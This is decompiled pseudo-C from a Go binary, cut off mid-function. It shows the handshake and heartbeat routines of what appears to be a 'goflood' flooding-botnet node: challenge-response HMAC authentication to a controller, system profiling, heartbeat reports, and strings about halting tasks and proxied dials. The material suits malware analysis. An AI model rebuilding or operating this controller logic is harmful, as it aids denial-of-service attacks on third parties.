         "handshake: %vHEARTBEAT:%s\n/proc/meminfodaemon-reloadaccess denieduser canceledPKCS1WithSHA1ECDSAWithSHA1CLIENT_RANDOMmaster secretkey expansioncipher_suitesbad AEAD ID: bad config ID in host nameCache-ControlLast-ModifiedAccept-RangesIf-None-MatchFQDN too longsocks connecttlsmaxrsasizeSHA256-RSAPSSSHA384-RSAPSSSHA512-RSAPSSemail addresstrailing dataSSL_CERT_FILElame referral/etc/servicesstop signal: wakeableSleepprofMemActiveprofMemFuturetraceStackTabexecRInternaltestRInternalGC sweep waitsynctest.WaitSIGQUIT: quitSIGKILL: killout of memory is nil, not value method heap metadata span.base()=bad flushGen created at: \n, not pointer != sweepgen  MB globals,  work.nproc=  nStackRoots= flushedWork double unlock s.spanclass=GC span queue MB) workers=min too large-byte block (runtime: val=runtime: seq= failed with timer_settimefatal error: runtime: gp=  idlethreads= syscalltick=load64 failedxadd64 failedxchg64 failedmp.g0 stack [nil stackbase}\n\tsched={pc:, gp->status= pluginpath= : unknown pc  called from runtime: pid=invalid base /etc/zoneinfoparsing time  out of range is too largeinvalid ASN.1shared_secretRING_BUFFER_2RING_BUFFER_1CONTEXT_MODESHUFFMAN_SPACEmatchLengths:dalTLDpSugct?HMAC-SHA2-256MLKEM768-P256empty integerunsupported: level 3 resetexchange fulltimer expiredsrmount errorpower failure3814697265625unknown errorname too longpath too longcrypto/subtlegocacheverifyhtml/templateinstallgorootinvalid UTF-8not availableinput too biggzip, deflateaccept-rangesauthorizationcache-controlcontent-rangeif-none-matchlast-modified#failfipscastHKDF-SHA2-256CHANGE_ME:7002CHANGE_ME_SALTsession openedreply send: %vhalt all tasksunknown op: %ssession closedbad record MACinternal errorX25519MLKEM768Content-Lengthunknown error unknown code: /etc/ssl/certsx509sha256skid/etc/protocolsunknown mode:  (core dumped)userArenaStateGC (dedicated)read mem statsupdatemaxprocsgcstoptheworldprofstackdepthtraceallocfreeGC assist waitfinalizer waitsync.Cond.WaitSIGABRT: aborts.allocCount= Value of type runtime: mmap(nil elem type! to finalizer..." /* TRUNCATED STRING LITERAL */
    ;
  }
  main_runSession_deferwrap1();
  return;
}

// ---- main.handshake @ 006c1320 ----

void main_handshake(net_Conn c,bufio_Reader *rd,error ~r0)

{
  char extraout_AL;
  char extraout_AL_00;
  internal_abi_ITab *in_RAX;
  long extraout_RAX;
  undefined8 *extraout_RAX_00;
  undefined8 *extraout_RAX_01;
  long extraout_RAX_02;
  long extraout_RAX_03;
  undefined8 *extraout_RAX_04;
  long extraout_RAX_05;
  undefined8 *extraout_RAX_06;
  internal_abi_ITab *extraout_RAX_07;
  internal_abi_ITab *extraout_RAX_08;
  func___hash_Hash **h;
  undefined *puVar1;
  ulong uVar2;
  bool needzero_00;
  internal_abi_ITab *extraout_RDX_00;
  void *extraout_RDX_01;
  uint8 *extraout_RDX_02;
  internal_abi_Type *extraout_RDX_04;
  uint8 *extraout_RDX_05;
  internal_abi_Type *extraout_RDX_06;
  bufio_Reader *extraout_RDX_07;
  long unaff_RBX;
  internal_abi_ITab *piVar3;
  internal_abi_Type *piVar4;
  undefined8 **ppuVar5;
  encoding_base64_Encoding *peVar6;
  internal_abi_ITab *piVar8;
  long lVar9;
  void *in_R9;
  long unaff_R14;
  string s_00;
  string s_01;
  hash_Hash ~r0_00;
  string ~r0_01;
  string format;
  string s_02;
  string format_00;
  string val;
  io_Writer w;
  string ~r0_02;
  string format_01;
  string val_00;
  io_Writer w_00;
  string ~r0_03;
  error ~r0_04;
  string ~r0_05;
  error ~r0_06;
  string format_02;
  error ~r0_07;
  string format_03;
  error ~r1;
  error ~r1_00;
  internal_abi_ITab *piStack0000000000000008;
  long lStack0000000000000010;
  __interface___ in_stack_ffffffffffffff28;
  error in_stack_ffffffffffffff40;
  int reply_len;
  int raw_len;
  int nonce_len;
  int nonce_cap;
  uintptr mac_itab;
  uint8 *reply_ptr;
  uint8 *raw_ptr;
  uint8 *nonce_ptr;
  uint8 *mac_data;
  long local_50;
  undefined *puStack_48;
  encoding_base64_Encoding *local_40;
  internal_abi_Type *piStack_38;
  internal_abi_Type *local_30;
  encoding_base64_Encoding *peStack_28;
  undefined8 *local_20 [2];
  internal_abi_ITab *local_10;
  bool needzero;
  bool needzero_01;
  bool needzero_02;
  internal_abi_ITab *extraout_RDX;
  internal_abi_ITab *extraout_RDX_03;
  uintptr uVar7;
  internal_abi_TypeAssert *s;
  
  piVar8 = (internal_abi_ITab *)~r0.data;
  ~r0_03.len = (internal_abi_Type *)~r0.tab;
  piVar4 = (internal_abi_Type *)c.data;
  peVar6 = (encoding_base64_Encoding *)c.tab;
  piStack0000000000000008 = in_RAX;
  lStack0000000000000010 = unaff_RBX;
  while (&mac_data <= *(uint8 ***)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
    rd = extraout_RDX_07;
  }
  ~r0_03.str = (uint8 *)rd;
  ~r1.data = in_R9;
  ~r1.tab = piVar8;
  bufio___Reader__ReadString((bufio_Reader *)peVar6,(uint8)piVar4,~r0_03,~r1);
  if (~r0_03.len != (internal_abi_Type *)0x0) {
    if (~r0_03.len != (internal_abi_Type *)0x0) {
      ~r0_03.len = (internal_abi_Type *)(~r0_03.len)->PtrBytes;
    }
    format.len = 1;
    format.str = &DAT_00000001;
    piVar4 = (internal_abi_Type *)&DAT_00000001;
    uVar7 = 1;
    ~r0_04.data = &local_30;
    ~r0_04.tab = extraout_RDX;
    local_30 = ~r0_03.len;
    peStack_28 = peVar6;
    fmt_errorf(format,in_stack_ffffffffffffff28,~r0_04);
    if (extraout_RAX == 0) {
      runtime_mallocgcSmallScanNoHeaderSC2(uVar7,piVar4,needzero,&DAT_00000001);
      extraout_RAX_00[1] = 0x12;
      *extraout_RAX_00 =
           "challenge recv: %vheartbeat send: %vunexpected messageexport restrictioninvalid character invalid IP-literalbufio: buffer fullcannot be negativeconnection refusedbad Content-Lengthx509negativeserial/etc/pki/tls/certsreflect.Value.Uintserver misbehaving/etc/nsswitch.confinvalid criteria: adaptivestackstartdontfreezetheworldtraceadvanceperiodtracebackancestorsgarbage collectionsync.RWMutex.RLockGC worker (active)stopping the worldwait until GC endssystem page size (  but memory size /gc/pauses:seconds because dotdotdotruntime: npages = invalid skip valueruntime: range = {index out of rangeruntime:   gp: gp=runtime: getg:  g=forEachP: not done in async preempt\ninstruction bytes:mp.gsignal stack [bad manualFreeListruntime: textAddr  frames elided...\n, locked to thread, synctest bubble value out of range: day out of rangeunknown time zone context.Backgroundunsupported KDF idunsupported KEM idat start of stringafter object valuein numeric literalheartbeat_responseDICTIONARY_NOT_SETCONTEXT_MAP_REPEATunknown dictionaryInvalid block typetableLog too largeunable to parse IPreflect.Value.Elemreflect.Value.Typereflect: Zero(nil)non-minimal lengthtruncated sequencesequence truncatedreflect.TypeAssertinput/output errorno child processesfile name too longno locks availableidentifier removedmultihop attemptedRFS specific errorstreams pipe erroroperation canceledsegmentation fault298023223876953125RCodeServerFailureuse of closed file/cpu.cfs_quota_us"
      ;
    }
    return;
  }
  s_02.len = (int)piVar4;
  s_02.str = peVar6->encode;
  ~r0_05.len = 0;
  ~r0_05.str = (uint8 *)extraout_RDX;
  strings_TrimSpace(s_02,~r0_05);
  runtime_memequal();
  if (extraout_AL == '\0') {
    runtime_mallocgcSmallScanNoHeaderSC2((uintptr)peVar6,piVar4,needzero_00,&DAT_00000001);
    extraout_RAX_01[1] = 0x14;
    *extraout_RAX_01 =
         "bad challenge prefixgoflood-node.serviceunknown PSK identitycertificate requiredbad encapsulated keyinitSessionTicketExthttplaxcontentlengthunknown address typecipher_suites kdf_idserver\'s certificatex509usefallbackrootsgetCert can\'t be nilinvalid UTF-8 stringx509: malformed spkiinvalid DNS responseunexpected network: floating point errorGC sweep terminationResetDebugLog (test)chan send (nil chan)flushing proc cachesSIGALRM: alarm clockSIGTERM: termination__vdso_clock_gettimeclose of nil channelinconsistent lockedmnotetsleep not on g0bad system page size to unallocated span/gc/scan/stack:bytes/gc/scan/total:bytes/gc/heap/frees:bytes/gc/gomemlimit:bytesp mcache not flushed markroot jobs done\npacer: assist ratio=workbuf is not emptybad use of bucket.mpbad use of bucket.bpruntime: double waitpreempt off reason: \" set to old value \"forcegc: phase errorgopark: bad g statusgo of nil func valueselectgo: bad wakeupsemaRoot rotateRightreflect.makeFuncStubtrace: out of memorywirep: already in gotime: invalid number/usr/share/zoneinfo/invalid write resultunsupported suite IDinvalid integer typejson: Unmarshal(nil)json: Unmarshal(nil json: error calling peer_allowed_to_sendnumber has no digitsbad karatsuba lengthzlib: invalid headerwindow size exceededsha3: Sum after Readmissing IPv6 addressunexpected characterreflect.Value.SetIntheader line too longunsupported KDF %04xasn1: syntax error: invalid request codebad font file formatconnection timed outis a named type filekey has been revokedstopped (tty output)urgent I/O condition37252902984619140625starting node processmalformed command: %sdecompression failureunsupported extensionbufio: negative countunknown address type command not supportedtls: KeyLogWriter: %wMLDSA44MLDSA65MLDSA87cipher_suites aead_idinvalid NumericStringinvalid ASN.1 elementinvalid ASN.1 integerinvalid ASN.1 BOOLEANx509: invalid versionunsupported operationreflect.Value.Complexsingle-request-reopenparsenetlinkrouteattrexec: already startednegative shift amountdataindependenttimingsystem goroutine wait/gc/h..." /* TRUNCATED STRING LITERAL */
    ;
    return;
  }
  runtime_memequal();
  if (extraout_AL_00 == '\0') {
    piVar3 = (internal_abi_ITab *)&DAT_0000000a;
  }
  else {
    piVar3 = (internal_abi_ITab *)0x0;
  }
  s_00.len = (int)encoding_base64_StdEncoding;
  s_00.str = (uint8 *)piVar4;
  ~r1_00.data = piVar8;
  ~r1_00.tab = piVar3;
  encoding_base64___Encoding__DecodeString(peVar6,s_00,(__uint8)in_stack_ffffffffffffff28,~r1_00);
  if (peVar6 != (encoding_base64_Encoding *)0x0) {
    if (peVar6 != (encoding_base64_Encoding *)0x0) {
      peVar6 = *(encoding_base64_Encoding **)(peVar6->encode + 8);
    }
    format_00.len = 1;
    format_00.str = &DAT_00000001;
    ~r0_03.len = (internal_abi_Type *)&DAT_00000001;
    uVar7 = 1;
    ~r0_06.data = &local_40;
    ~r0_06.tab = extraout_RDX_00;
    local_40 = peVar6;
    piStack_38 = piVar4;
    fmt_errorf(format_00,in_stack_ffffffffffffff28,~r0_06);
    if (extraout_RAX_03 == 0) {
      runtime_mallocgcSmallScanNoHeaderSC2(uVar7,~r0_03.len,needzero_01,&DAT_00000001);
      extraout_RAX_04[1] = 0x10;
      *extraout_RAX_04 =
           "nonce decode: %vbad duration: %sGF_LOOP_DELAY_MSno renegotiationSignatureScheme(bad cipher suitecheckSessionExts0123456789ABCDEFinvalid host: %whttpcookiemaxnumhost unreachabletls: certificatelen out of range0123456789abcdefdataEncipherment/etc/resolv.confhostLookupOrder=non-IPv4 addressnon-IPv6 addressunknown network no colon on lineexec: no commandinteger overflowdecoratemappingsgcshrinkstackofftracefpunwindoffGC scavenge waitGC worker (idle)page trace flushselect (durable)SIGNONE: no trap__vdso_getrandomheap reservation/gc/gogc:percent, not a functiongc: unswept span KiB work (bg),  mheap.sweepgen=runtime: nelems=workbuf is emptymSpanList.removemSpanList.insertbad special kindpage alloc indexbad summary dataruntime: addr = runtime: base = runtime: head =  already; errno=\nruntime stack:\ninvalid g statusGOTRACEBACK=nonebad g transitionschedule: in cgoreflect mismatch untyped locals missing stackmapbad symbol tablenon-Go function\npointerless type not in ranges:\ngetrandom statessigaction failedtime: bad [0-9]*cryptocustomrandavx512vpclmulqdqcontext canceledGo struct field ChaCha20Poly1305binary.BigEndiandivision by zeroBLOCK_TYPE_TREESEXUBERANT_NIBBLENEEDS_MORE_INPUTCRC check failed: value of type Content-Languagecontent-encodingGODEBUG: value \"invalid key sizeTLSv1.3-SHA2-256TLSv1.2-SHA2-256length too largeinvalid argumentinvalid exchangeobject is remotemessage too longno route to hostremote I/O errorstopped (signal)2384185791015625invalid bit sizeinvalid dns nameRCodeFormatErrorunpacking headerallowmultiplevcscontent-languagecontent-locationwww-authenticate HTTP/1.1\r\nHost: proxy CONNECT: %s%s -> %s:%s (%ds)/proc/self/statusRandomized-NoALPNdecryption failedhandshake failureillegal parametermissing extensionunrecognized nameurlmaxqueryparamsTransfer-EncodingIf-Modified-Sincemessage too large/etc/ssl/cert.peminvalid BMPStringinvalid IA5String0123456789ABCDEFX0123456789abcdefxreflect.Value.Intpidfd_send_signal\nos/exec.Command(exec: killing Cmdexec: not startedcontainermaxprocsgoroutine profileAllThreadsSyscallGC as..." /* TRUNCATED STRING LITERAL */
      ;
    }
    return;
  }
  s_01.len = (int)extraout_RDX_00;
  s_01.str = (uint8 *)piVar4;
  h = (func___hash_Hash **)main_challengeKey.len;
  runtime_stringtoslicebyte((runtime_tmpBuf *)0x0,s_01,(__uint8)in_stack_ffffffffffffff28);
  ~r0_00.data = extraout_RDX_01;
  ~r0_00.tab = (internal_abi_ITab *)piVar4;
  crypto_hmac_New(h,(__uint8)in_stack_ffffffffffffff28,~r0_00);
  (**(code **)(extraout_RAX_02 + 0x38))(piVar3);
  peVar6 = (encoding_base64_Encoding *)0x0;
  (**(code **)(extraout_RAX_02 + 0x30))(0);
  ~r0_01.len = (int)encoding_base64_StdEncoding;
  ~r0_01.str = (uint8 *)piVar4;
  encoding_base64___Encoding__EncodeToString(peVar6,(__uint8)in_stack_ffffffffffffff28,~r0_01);
  local_10 = piStack0000000000000008;
  if (piStack0000000000000008 != (internal_abi_ITab *)0x0) {
    peVar6 = *(encoding_base64_Encoding **)main__typeAssert_2;
    uVar2 = (ulong)piStack0000000000000008->Hash;
    do {
      lVar9 = (uVar2 & (ulong)peVar6) * 0x10;
      piVar4 = (internal_abi_Type *)main__typeAssert_2;
      if (*(internal_abi_Type **)(main__typeAssert_2 + lVar9 + 8) == piStack0000000000000008->Type)
      {
        local_10 = *(internal_abi_ITab **)(main__typeAssert_2 + lVar9 + 0x10);
        goto LAB_006c15ea;
      }
      uVar2 = uVar2 + 1;
    } while (*(internal_abi_Type **)(main__typeAssert_2 + lVar9 + 8) != (internal_abi_Type *)0x0);
    runtime_typeAssert((internal_abi_TypeAssert *)peVar6,(internal_abi_Type *)main__typeAssert_2,
                       piStack0000000000000008);
    local_10 = extraout_RAX_08;
  }
LAB_006c15ea:
  val.len = (int)piVar4;
  val.str = peVar6->encode;
  runtime_convTstring(val,local_10);
  local_20[0] = &DAT_00a493a8;
  ppuVar5 = local_20;
  w.data = ppuVar5;
  w.tab = (internal_abi_ITab *)0x3;
  s = (internal_abi_TypeAssert *)0x3;
  format_02.len = (int)&DAT_007360e8;
  format_02.str = extraout_RDX_02;
  puVar1 = &DAT_007360e8;
  fmt_Fprintf(w,format_02,in_stack_ffffffffffffff28,1,in_stack_ffffffffffffff40);
  if (lStack0000000000000010 != 0) {
    if (lStack0000000000000010 != 0) {
      lStack0000000000000010 = *(long *)(lStack0000000000000010 + 8);
    }
    format_01.len = 1;
    format_01.str = &DAT_00000001;
    ~r0_03.len = (internal_abi_Type *)&DAT_00000001;
    uVar7 = 1;
    ~r0_07.data = &local_50;
    ~r0_07.tab = extraout_RDX_03;
    local_50 = lStack0000000000000010;
    puStack_48 = puVar1;
    fmt_errorf(format_01,in_stack_ffffffffffffff28,~r0_07);
    if (extraout_RAX_05 == 0) {
      runtime_mallocgcSmallScanNoHeaderSC2(uVar7,~r0_03.len,needzero_02,&DAT_00000001);
      extraout_RAX_06[1] = 0xe;
      *extraout_RAX_06 =
           "reply send: %vhalt all tasksunknown op: %ssession closedbad record MACinternal errorX25519MLKEM768Content-Lengthunknown error unknown code: /etc/ssl/certsx509sha256skid/etc/protocolsunknown mode:  (core dumped)userArenaStateGC (dedicated)read mem statsupdatemaxprocsgcstoptheworldprofstackdepthtraceallocfreeGC assist waitfinalizer waitsync.Cond.WaitSIGABRT: aborts.allocCount= Value of type runtime: mmap(nil elem type! to finalizer  finalizers + GC worker initruntime: full=runtime: want=scan: class L MB; allocated allspans arrayscavenge indexno deferreturnbad restart PC, called from\n-thread limit\nstopm spinningruntime: p id  nmidlelocked= needspinning= schedticks=[ randinit twicestore64 failedsemaRoot queuebad allocCountbad span statestack overflow untyped args  out of range no module data in goroutine runtime: goid=invalid syntax: extra text: zero parameterunexpected EOF.WithDeadline(Raw Public Keyexplicit_primeexplicit_char2BLOCK_LENGTH_2BLOCK_LENGTH_1unknown dsbyteunsafe.Pointer on zero Valueunknown methodAccept-CharsetDkim-Signaturecontent-lengthREQUEST_METHODMLKEM1024-P384data truncatedno such deviceis a directorytext file busyfile too largetoo many linkslevel 3 haltedlevel 2 haltedprotocol errortoo many userswindow changed1907348632812595367431640625RCodeNameErrorResourceHeaderunreachable:  malformed filesyscall failedcrypto/fips140mime/multipartasynctimerchansurrogate pairunknown optionaccept-charsetdial %s (%d/%d)dial failed: %vrecord overflowbad certificatePKCS1WithSHA256PKCS1WithSHA384PKCS1WithSHA512ClientAuthType(unknown versionclient finishedserver finishedurlstrictcolonsunexpected typebad trailer keyAccept-Encodingtlsdemote256eccextensions typeextensions datax509usepolicieskeyEnciphermentmissing addressunknown networknot a directorycopy_file_rangecomputeMaxProcsupdateMaxProcsGallocmRInternalGC (fractional)write heap dumpasyncpreemptoffcheckfinalizerstracebacklabelsforce gc (idle)sync.Mutex.Lockruntime.Goschedmalloc deadlockruntime error: scan missed a gmisaligned maskruntime: min = runtime: inUse=runti..." /* TRUNCATED STRING LITERAL */
      ;
    }
    return;
  }
  ~r0_02.len = (int)ppuVar5;
  ~r0_02.str = (uint8 *)s;
  main_sysProfile(~r0_02);
  ~r0_03.len = extraout_RDX_04;
  if (piStack0000000000000008 != (internal_abi_ITab *)0x0) {
    ~r0_03.len = piStack0000000000000008->Type;
    s = *(internal_abi_TypeAssert **)main__typeAssert_3;
    uVar2 = (ulong)piStack0000000000000008->Hash;
    do {
      lVar9 = (uVar2 & (ulong)s) * 0x10;
      ppuVar5 = (undefined8 **)main__typeAssert_3;
      if (*(internal_abi_Type **)(main__typeAssert_3 + lVar9 + 8) == ~r0_03.len) {
        piStack0000000000000008 = *(internal_abi_ITab **)(main__typeAssert_3 + lVar9 + 0x10);
        goto LAB_006c1701;
      }
      uVar2 = uVar2 + 1;
    } while (*(internal_abi_Type **)(main__typeAssert_3 + lVar9 + 8) != (internal_abi_Type *)0x0);
    runtime_typeAssert(s,(internal_abi_Type *)main__typeAssert_3,(internal_abi_ITab *)~r0_03.len);
    piStack0000000000000008 = extraout_RAX_07;
    ~r0_03.len = extraout_RDX_06;
  }
LAB_006c1701:
  val_00.len = (int)ppuVar5;
  val_00.str = (uint8 *)s;
  local_10 = piStack0000000000000008;
  runtime_convTstring(val_00,~r0_03.len);
  local_20[0] = &DAT_00a493a8;
  w_00.data = local_20;
  w_00.tab = (internal_abi_ITab *)&DAT_0000000d;
  format_03.len =
       (int)
       "HEARTBEAT:%s\n/proc/meminfodaemon-reloadaccess denieduser canceledPKCS1WithSHA1ECDSAWithSHA1CLIENT_RANDOMmaster secretkey expansioncipher_suitesbad AEAD ID: bad config ID in host nameCache-ControlLast-ModifiedAccept-RangesIf-None-MatchFQDN too longsocks connecttlsmaxrsasizeSHA256-RSAPSSSHA384-RSAPSSSHA512-RSAPSSemail addresstrailing dataSSL_CERT_FILElame referral/etc/servicesstop signal: wakeableSleepprofMemActiveprofMemFuturetraceStackTabexecRInternaltestRInternalGC sweep waitsynctest.WaitSIGQUIT: quitSIGKILL: killout of memory is nil, not value method heap metadata span.base()=bad flushGen created at: \n, not pointer != sweepgen  MB globals,  work.nproc=  nStackRoots= flushedWork double unlock s.spanclass=GC span queue MB) workers=min too large-byte block (runtime: val=runtime: seq= failed with timer_settimefatal error: runtime: gp=  idlethreads= syscalltick=load64 failedxadd64 failedxchg64 failedmp.g0 stack [nil stackbase}\n\tsched={pc:, gp->status= pluginpath= : unknown pc  called from runtime: pid=invalid base /etc/zoneinfoparsing time  out of range is too largeinvalid ASN.1shared_secretRING_BUFFER_2RING_BUFFER_1CONTEXT_MODESHUFFMAN_SPACEmatchLengths:dalTLDpSugct?HMAC-SHA2-256MLKEM768-P256empty integerunsupported: level 3 resetexchange fulltimer expiredsrmount errorpower failure3814697265625unknown errorname too longpath too longcrypto/subtlegocacheverifyhtml/templateinstallgorootinvalid UTF-8not availableinput too biggzip, deflateaccept-rangesauthorizationcache-controlcontent-rangeif-none-matchlast-modified#failfipscastHKDF-SHA2-256CHANGE_ME:7002CHANGE_ME_SALTsession openedreply send: %vhalt all tasksunknown op: %ssession closedbad record MACinternal errorX25519MLKEM768Content-Lengthunknown error unknown code: /etc/ssl/certsx509sha256skid/etc/protocolsunknown mode:  (core dumped)userArenaStateGC (dedicated)read mem statsupdatemaxprocsgcstoptheworldprofstackdepthtraceallocfreeGC assist waitfinalizer waitsync.Cond.WaitSIGABRT: aborts.allocCount= Value of type runtime: mmap(nil elem type! to finalizer  finalizers ..." /* TRUNCATED STRING LITERAL */
  ;
  format_03.str = extraout_RDX_05;
  fmt_Fprintf(w_00,format_03,in_stack_ffffffffffffff28,1,in_stack_ffffffffffffff40);
  return;
}

// ---- main.heartbeatLoop @ 006c1860 ----

void main_heartbeatLoop(net_Conn c)

{
  char cVar1;
  int iVar2;
  char extraout_AL;
  long in_RAX;
  char *extraout_RAX;
  int extraout_RAX_00;
  ulong uVar3;
  char *pcVar4;
  ulong uVar5;
  uint8 *extraout_RDX;
  uint8 *puVar6;
  void *key;
  void *extraout_RDX_00;
  <_chan_time_Time x;
  uint8 *extraout_RDX_01;
  <_chan_time_Time extraout_RDX_04;
  int new;
  <_chan_time_Time unaff_RBX;
  <_chan_time_Time phVar7;
  time_Ticker *~r0;
  internal_runtime_maps_Map *m;
  sync_Mutex *t;
  int iVar8;
  internal_abi_MapType *typ;
  long unaff_R14;
  bool bVar9;
  string ~r0_00;
  string val;
  io_Writer w;
  string format;
  string tag;
  string format_00;
  string ~r0_01;
  string msg;
  long lStack0000000000000008;
  <_chan_time_Time phStack0000000000000010;
  __interface___ in_stack_ffffffffffffff58;
  error in_stack_ffffffffffffff70;
  code *local_30;
  undefined1 local_28 [8];
  undefined1 local_20 [16];
  code **local_10;
  uint8 *extraout_RDX_02;
  uint8 *extraout_RDX_03;
  
  ~r0 = (time_Ticker *)c.data;
  typ = (internal_abi_MapType *)c.tab;
  lStack0000000000000008 = in_RAX;
  phStack0000000000000010 = unaff_RBX;
  while (local_28 <= *(undefined1 **)(unaff_R14 + 0x10)) {
    runtime_morestack_noctxt();
  }
  time_NewTicker((time_Duration)typ,~r0);
  local_30 = main_heartbeatLoop_deferwrap1;
  local_10 = &local_30;
  puVar6 = extraout_RDX;
  do {
    runtime_chanrecv2((runtime_hchan *)typ,~r0,SUB81(puVar6,0));
    if (extraout_AL == '\0') {
      (**local_10)();
      return;
    }
    m = (internal_runtime_maps_Map *)&DAT_00000001;
    LOCK();
    bVar9 = main_poolMu.mu.state == 0;
    if (bVar9) {
      main_poolMu.mu.state = 1;
    }
    UNLOCK();
    key = (void *)CONCAT71(0xb237,bVar9);
    if (!bVar9) {
      internal_sync___Mutex__lockSlow(&main_poolMu.mu);
      key = extraout_RDX_00;
    }
    runtime_mapaccess1(typ,m,key,&stack0x00000008);
    cVar1 = *extraout_RAX;
    t = &main_poolMu;
    LOCK();
    iVar2 = main_poolMu.mu.state + -1;
    UNLOCK();
    new = main_poolMu.mu.state + -1;
    main_poolMu.mu.state = iVar2;
    if (new != 0) {
      internal_sync___Mutex__unlockSlow(&main_poolMu.mu,new);
    }
    if (cVar1 == '\0') {
      (**local_10)();
      return;
    }
    ~r0_00.len = (int)t;
    ~r0_00.str = (uint8 *)typ;
    main_sysProfile(~r0_00);
    phVar7 = phStack0000000000000010;
    x = phStack0000000000000010;
    if (lStack0000000000000008 != 0) {
      t = *(sync_Mutex **)(lStack0000000000000008 + 8);
      uVar3 = (ulong)*(uint *)(lStack0000000000000008 + 0x10);
      do {
        uVar5 = uVar3 & *(ulong *)main__typeAssert_4;
        typ = (internal_abi_MapType *)main__typeAssert_4;
        if (*(internal_abi_Type **)(main__typeAssert_4 + uVar5 * 0x10 + 8) == (internal_abi_Type *)t
           ) goto LAB_006c19c5;
        uVar3 = uVar3 + 1;
      } while (*(internal_abi_Type **)(main__typeAssert_4 + uVar5 * 0x10 + 8) !=
               (internal_abi_Type *)0x0);
      runtime_typeAssert((internal_abi_TypeAssert *)main__typeAssert_4,(internal_abi_Type *)t,
                         (internal_abi_ITab *)phStack0000000000000010);
      x = extraout_RDX_04;
    }
LAB_006c19c5:
    val.len = (int)t;
    val.str = (uint8 *)typ;
    runtime_convTstring(val,x);
    local_20._0_8_ = &DAT_00a493a8;
    ~r0 = (time_Ticker *)local_20;
    w.data = ~r0;
    w.tab = (internal_abi_ITab *)&DAT_0000000d;
    typ = (internal_abi_MapType *)&DAT_0000000d;
    format_00.len =
         (int)
         "HEARTBEAT:%s\n/proc/meminfodaemon-reloadaccess denieduser canceledPKCS1WithSHA1ECDSAWithSHA1CLIENT_RANDOMmaster secretkey expansioncipher_suitesbad AEAD ID: bad config ID in host nameCache-ControlLast-ModifiedAccept-RangesIf-None-MatchFQDN too longsocks connecttlsmaxrsasizeSHA256-RSAPSSSHA384-RSAPSSSHA512-RSAPSSemail addresstrailing dataSSL_CERT_FILElame referral/etc/servicesstop signal: wakeableSleepprofMemActiveprofMemFuturetraceStackTabexecRInternaltestRInternalGC sweep waitsynctest.WaitSIGQUIT: quitSIGKILL: killout of memory is nil, not value method heap metadata span.base()=bad flushGen created at: \n, not pointer != sweepgen  MB globals,  work.nproc=  nStackRoots= flushedWork double unlock s.spanclass=GC span queue MB) workers=min too large-byte block (runtime: val=runtime: seq= failed with timer_settimefatal error: runtime: gp=  idlethreads= syscalltick=load64 failedxadd64 failedxchg64 failedmp.g0 stack [nil stackbase}\n\tsched={pc:, gp->status= pluginpath= : unknown pc  called from runtime: pid=invalid base /etc/zoneinfoparsing time  out of range is too largeinvalid ASN.1shared_secretRING_BUFFER_2RING_BUFFER_1CONTEXT_MODESHUFFMAN_SPACEmatchLengths:dalTLDpSugct?HMAC-SHA2-256MLKEM768-P256empty integerunsupported: level 3 resetexchange fulltimer expiredsrmount errorpower failure3814697265625unknown errorname too longpath too longcrypto/subtlegocacheverifyhtml/templateinstallgorootinvalid UTF-8not availableinput too biggzip, deflateaccept-rangesauthorizationcache-controlcontent-rangeif-none-matchlast-modified#failfipscastHKDF-SHA2-256CHANGE_ME:7002CHANGE_ME_SALTsession openedreply send: %vhalt all tasksunknown op: %ssession closedbad record MACinternal errorX25519MLKEM768Content-Lengthunknown error unknown code: /etc/ssl/certsx509sha256skid/etc/protocolsunknown mode:  (core dumped)userArenaStateGC (dedicated)read mem statsupdatemaxprocsgcstoptheworldprofstackdepthtraceallocfreeGC assist waitfinalizer waitsync.Cond.WaitSIGABRT: aborts.allocCount= Value of type runtime: mmap(nil elem type! to finalizer  finalizers ..." /* TRUNCATED STRING LITERAL */
    ;
    format_00.str = extraout_RDX_01;
    pcVar4 = 
    "HEARTBEAT:%s\n/proc/meminfodaemon-reloadaccess denieduser canceledPKCS1WithSHA1ECDSAWithSHA1CLIENT_RANDOMmaster secretkey expansioncipher_suitesbad AEAD ID: bad config ID in host nameCache-ControlLast-ModifiedAccept-RangesIf-None-MatchFQDN too longsocks connecttlsmaxrsasizeSHA256-RSAPSSSHA384-RSAPSSSHA512-RSAPSSemail addresstrailing dataSSL_CERT_FILElame referral/etc/servicesstop signal: wakeableSleepprofMemActiveprofMemFuturetraceStackTabexecRInternaltestRInternalGC sweep waitsynctest.WaitSIGQUIT: quitSIGKILL: killout of memory is nil, not value method heap metadata span.base()=bad flushGen created at: \n, not pointer != sweepgen  MB globals,  work.nproc=  nStackRoots= flushedWork double unlock s.spanclass=GC span queue MB) workers=min too large-byte block (runtime: val=runtime: seq= failed with timer_settimefatal error: runtime: gp=  idlethreads= syscalltick=load64 failedxadd64 failedxchg64 failedmp.g0 stack [nil stackbase}\n\tsched={pc:, gp->status= pluginpath= : unknown pc  called from runtime: pid=invalid base /etc/zoneinfoparsing time  out of range is too largeinvalid ASN.1shared_secretRING_BUFFER_2RING_BUFFER_1CONTEXT_MODESHUFFMAN_SPACEmatchLengths:dalTLDpSugct?HMAC-SHA2-256MLKEM768-P256empty integerunsupported: level 3 resetexchange fulltimer expiredsrmount errorpower failure3814697265625unknown errorname too longpath too longcrypto/subtlegocacheverifyhtml/templateinstallgorootinvalid UTF-8not availableinput too biggzip, deflateaccept-rangesauthorizationcache-controlcontent-rangeif-none-matchlast-modified#failfipscastHKDF-SHA2-256CHANGE_ME:7002CHANGE_ME_SALTsession openedreply send: %vhalt all tasksunknown op: %ssession closedbad record MACinternal errorX25519MLKEM768Content-Lengthunknown error unknown code: /etc/ssl/certsx509sha256skid/etc/protocolsunknown mode:  (core dumped)userArenaStateGC (dedicated)read mem statsupdatemaxprocsgcstoptheworldprofstackdepthtraceallocfreeGC assist waitfinalizer waitsync.Cond.WaitSIGABRT: aborts.allocCount= Value of type runtime: mmap(nil elem type! to finalizer  finalizers ..." /* TRUNCATED STRING LITERAL */
    ;
    fmt_Fprintf(w,format_00,in_stack_ffffffffffffff58,1,in_stack_ffffffffffffff70);
    puVar6 = extraout_RDX_02;
    if (phVar7 != (<_chan_time_Time)0x0) {
      if (phVar7 != (<_chan_time_Time)0x0) {
        phVar7 = (<_chan_time_Time)phVar7->dataqsiz;
      }
      format.len = 1;
      format.str = &DAT_00000001;
      iVar8 = 1;
      ~r0_01.len = (int)local_20;
      ~r0_01.str = extraout_RDX_02;
      local_20._0_8_ = phVar7;
      local_20._8_8_ = pcVar4;
      fmt_Sprintf(format,in_stack_ffffffffffffff58,~r0_01);
      tag.len = iVar8;
      tag.str = &DAT_00000012;
